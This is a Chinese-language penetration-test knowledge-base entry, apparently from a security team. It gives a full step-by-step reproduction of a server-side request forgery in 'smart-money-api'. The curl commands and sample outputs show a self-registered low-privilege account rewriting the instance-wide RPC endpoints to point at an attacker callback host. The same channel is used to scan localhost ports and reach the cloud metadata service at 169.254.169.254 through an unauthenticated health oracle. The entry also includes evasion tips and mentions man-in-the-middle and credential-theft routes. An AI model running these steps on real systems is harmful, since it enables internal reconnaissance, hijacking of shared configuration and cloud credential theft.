# smart-money-api：低权 JWT 改写 /settings/rpc → 服务端主动出站（server-side request validation）

## 一句话
`role=user` / `isAdmin=false` / `permissions=[]` 的自助注册账号即可 `PATCH /api/v1/settings/rpc` 把**全实例**的 RPC 端点数组改写为任意 URL；服务端随后主动对写入的 URL 发起 HTTP POST（JSON-RPC `getHealth`，`User-Agent: node`），源 IP 是服务端自己的出口 ⇒ 完整服务端请求伪造，可直接打 `127.0.0.1` / 内网段 / 云元数据地址做服务与端口探测。免鉴权的 `GET /api/v1/health` 的 `rpc` 组件（`status` / `latencyMs` / `message`）是同源观测信道。

## 前置
- 目标 443 可达；`curl -k --noproxy '*'` 直连（走平台/企业代理会被改写，本类目标最常见的假阴性）；证书 CN 与 IP 不一致必须 `-k`。
- 一个可收信邮箱（一次性邮箱域即可），用于 `POST /api/v1/auth/email-verification-code` → `POST /api/v1/auth/register` 自助开号。判据：`user.permissions` 必须是空数组、`isAdmin=false`。
- 验证者需一个目标可达的回连地址（公网 IP + 监听端口）；没有回连条件时，退化为「`/api/v1/health` 的 rpc 组件 status/latencyMs 翻转」盲判据（见 Step 5b）。
- 串行 ≥1.5s；写前必须 `GET` 备份原值，结束前原样写回。

## 复现步骤

### Step 0 取最低权限 JWT
```bash
H='https://<API_HOST>'; C=(--noproxy '*' -k -sS -A "$UA")
curl "${C[@]}" -X POST "$H/api/v1/auth/email-verification-code" \
  -H 'Content-Type: application/json' -d '{"email":"<MAILBOX>"}'
#  → 201 {"success":true,"message":"Verification code sent","data":{"expiresIn":600}}
curl "${C[@]}" -X POST "$H/api/v1/auth/register" \
  -H 'Content-Type: application/json' \
  -d '{"email":"<MAILBOX>","password":"<PASS>","verificationCode":"<CODE>"}'
#  → 201 {"data":{"accessToken":"...","user":{"role":"user","isAdmin":false,"permissions":[]}}}
TOK='<accessToken>'
```

### Step 1 备份原值（务必做）
```bash
curl "${C[@]}" -H "Authorization: Bearer $TOK" "$H/api/v1/settings/rpc"
#  → 200 {"success":true,"message":"OK","data":[]}
```

### Step 2 起一个会回 JSON-RPC 的监听端
```python
# 0.0.0.0:18081，最小 socketserver：读请求 → 回 HTTP/1.1 200 + JSON
# 需把 <OOB_IP> 换成验证者公网 IP，并确认目标到该端口出站可达
```

### Step 3 写入任意 URL（DTO 必填 url/label/chain/priority，body 是数组）
```bash
curl "${C[@]}" -X PATCH "$H/api/v1/settings/rpc" \
  -H "Authorization: Bearer $TOK" -H 'Content-Type: application/json' \
  -d '[{"url":"http://<OOB_IP>:18081","label":"p1","chain":"solana","priority":1}]'
#  → 200 {"success":true,"message":"RPC endpoints updated","data":[{"id":"...","chain":"solana","isEnabled":true,"label":"p1","priority":1,"url":"http://<OOB_IP>:18081"}]}
```
写入即落库（回显带服务端生成的 id），不是回显假象。

### Step 4 观测（带外 + 带内双判据）
```bash
curl "${C[@]}" "$H/api/v1/health"    # 免鉴权
#  改前：rpc {"status":"unhealthy"/"degraded","message":"No enabled RPC endpoints configured."}
#  改后：rpc {"status":"healthy","latencyMs":357,"message":"1/1 enabled RPC endpoints reachable."}
```
监听端应收到（逐条同构）：
```
POST / HTTP/1.1
host: <OOB_IP>:18081
Content-Type: application/json
user-agent: node
accept-encoding: gzip, deflate

{"id":1,"jsonrpc":"2.0","method":"getHealth","params":[]}
```
**三条判据同时成立才算实锤**：① PATCH 200 且回读能读到所写 URL；② 监听端实收来自目标出口 IP 的 POST（本例 3 条，源 IP 与站点同源）；③ 免鉴权 `/api/v1/health` 的 rpc 组件 status/latencyMs 随之翻转（空白对照：改前 "No enabled RPC endpoints configured." → 改后 healthy/1-1 reachable → 改回 unhealthy/0-3，三次取值互不相同，排除固定文案）。

### Step 5 内网/本机探测（同一信道）
一次写入多条，`priority` 1..N：
```bash
curl "${C[@]}" -X PATCH "$H/api/v1/settings/rpc" \
  -H "Authorization: Bearer $TOK" -H 'Content-Type: application/json' \
  -d '[{"url":"http://127.0.0.1:80","label":"probe-80","chain":"solana","priority":1},
       {"url":"http://127.0.0.1:888","label":"probe-888","chain":"solana","priority":2},
       {"url":"http://127.0.0.1:5432","label":"probe-5432","chain":"solana","priority":3},
       {"url":"http://127.0.0.1:6379","label":"probe-6379","chain":"solana","priority":4}]'
#  → 全部落库；GET /api/v1/health → rpc {"status":"unhealthy","latencyMs":19,"message":"0/3 enabled RPC endpoints reachable."}
```
注意分母：**只探测 priority 最小的前 3 条**。所以一次探测窗口只有 3 个端口，要测更多端口必须分批改写。用 `latencyMs` 区分「连不上（快） / 有服务但不回 JSON-RPC（慢或报错）」，用 `message` 的 `x/y reachable` 计数做端口存活 oracle。

### Step 5b 云元数据 IMDS 探测（无回连条件时的纯带内盲判据）
适用：没有公网回连监听，只有免鉴权的 `/api/v1/health`。2026-11-12 在本产品实测命中 `169.254.169.254:80`。

前置：
- 同一低权 JWT；目标主机能路由 link-local `169.254.169.254`（云实例元数据服务 HTTP 面）。
- 每轮 PATCH 数组按 `priority` 升序**只探测前 3 条**，第 4 条起完全不发请求 ⇒ 候选必须 ≤3/批；批内有命中后再做单点隔离。

流程：
1. 备份：`GET /api/v1/settings/rpc`（期望 `data:[]`）。
2. 批探：PATCH 3 个候选（priority 1/2/3）→ `GET /api/v1/health` 读 rpc 组件 `message` 的 `x/3 enabled RPC endpoints reachable`。
3. 单点隔离：`x≥1` 时逐个改写为单条 `[{"url":"<候选>",...,"priority":1}]` 复测，把分母压到 1，`1/1` = 命中者确定，`0/1` = 淘汰。
4. 路径级阴性对照（关键）：对已命中主机同端口换一个不存在路径（如 `/__nopath_7f3a91__`）。若 `1/1 healthy` → `0/1 unhealthy`，说明后端要求带业务语义的 HTTP 应答，不是「TCP 端口开着就算」。
5. 复原：PATCH `[]` → GET 复核 `data:[]` 与备份一致。

实测结果（本目标，30 发，串行 ≥3s，`--noproxy '*'`）：
- `http://169.254.169.254:80` → `GET /api/v1/health` rpc `status=healthy`、`latencyMs=54–223`、`"1/1 enabled RPC endpoints reachable."`。
- `http://169.254.169.254/latest/meta-data/` → 同样 `1/1 healthy`（223ms）⇒ URL 路径被完整使用，服务端请求进入 IMDS 应答面。
- 阴性对照 `http://169.254.169.254:80/__nopath_7f3a91__` → `unhealthy`、`0/1`、314ms。
- `http://100.100.100.200:80` → `unhealthy 0/1`、3003ms 固定超时（网络黑洞，非阿里云环境弱指纹）。
- `127.0.0.1:3000/8080/9229/2375/8545/8899/8888`、`172.17.0.1:80/888/3000` → 全 `0/N`，3–15ms 立即拒绝。

延迟分档判读（同一 oracle 通用）：
- 3–15ms + `0/1` = 目标端口关闭（SYN→RST），不是被防火墙过滤；
- ~3000ms 固定超时 + `0/1` = 路由黑洞/丢包（例如非本云环境的元数据地址）；
- 几十~几百 ms + `1/1 healthy` = 有 HTTP 服务真实应答。

边界与失败原因：
- 该信道只发 JSON-RPC `getHealth` POST，**能证明 IMDS HTTP 面可达，但不等于能取回元数据正文**。IMDSv2 需先 `PUT /latest/api/token` 拿 token；这种单发 POST 通道通常拿不到。要拿实例角色临时凭据，取决于后端是否允许 GET / 跟随重定向 / 回显响应体。
- 若 `/api/v1/health` 里没有 rpc 组件，先确认健康检查开启，再谈判据。
- 只探前 3 条 priority：一次写 4 条以上会把后面的候选误判为「不可达」。
- 不要把 3003ms 当「端口开放但慢」，固定超时是丢包特征；也不要把 3ms 的 `0/1` 当「被防火墙挡」，那是 RST。

### Step 6 复原（必做）
```bash
curl "${C[@]}" -X PATCH "$H/api/v1/settings/rpc" -H "Authorization: Bearer $TOK" \
  -H 'Content-Type: application/json' -d '[]'
curl "${C[@]}" -H "Authorization: Bearer $TOK" "$H/api/v1/settings/rpc"   # 复核 data=[]
```

## 判据 / 常见失败原因
1. **body 必须是数组**：发 `{}` 会 400「Expected array, received object」，最容易被误读成「无权限」。
2. **PATCH 403**：说明该实例已补齐 AdminGuard，本条不成立（同前缀 `/settings/collector` 正常应为 403，可作对照）。
3. **PATCH 200 但回读不变**：空实现/no-op，判据一律以回读为准，不看响应文案。
4. **health 不变**：先确认 `rpc` 组件在 `/api/v1/health` 里存在（有的构建把 RPC 健康检查关了），再确认写入的 URL 从服务端出站可达（DNS/防火墙/端口）。
5. **监听端收不到**：服务端只探前 3 条 priority；也可能只接受 http（不要写 https 自签）；确认没有经过企业代理。
6. **走代理 / mitm 会造成全阴性**：curl 必须 `--noproxy '*'`，且用 `-k` 打 IP。
7. **别忘复原**：写的是全实例共享配置，会影响所有用户；结束前必须写回备份值并读回复核。
8. **IMDS 判据别只做一发**：批探 → 单点隔离 → 路径级阴性对照，三步都过才能排除「端口通」和「固定文案」两种假阳性。

## 影响
- 任意自助注册用户可获得一个由服务端发起的任意 URL HTTP POST 原语（server-side request validation）：探测 127.0.0.1 / 内网段服务与端口、访问仅内网可达的 HTTP 服务、以服务端源 IP 触发内部回调。
- 实测该系统所在主机可路由到 `169.254.169.254:80`（云实例元数据服务 HTTP 面），是通往实例角色临时凭据 / 用户数据 / USERDATA 的直接入口（本轮仅证明可达性，未取回正文）。
- 同时可把全实例 RPC 端点指向验证者服务器 → 影响所有用户的链上查询可用性与数据来源（可做中间人返回伪造 RPC 结果）。

## 关联
- 同产品写面（rules/telegram/rpc 三处漏挂管理员守卫）见 kb#28259——本条是该写面在 `rpc` 上的能力升级与决定性带外实证。
- 同主机零鉴权面（`/api/v1/health` + `/api/docs-json` 73 条接口清单）见 kb#28208，先读文档拿全路径再验证本条。
- 本条 IMDS 命中为该写面的能力落地证据（finding#2889）：低权 → 任意 URL → 云元数据 HTTP 面。
- 检索词：smart-money-api、settings/rpc、server-side request validation、getHealth、user-agent node、BullMQ、NestJS、IMDS、169.254.169.254、cloud metadata、blind SSRF oracle。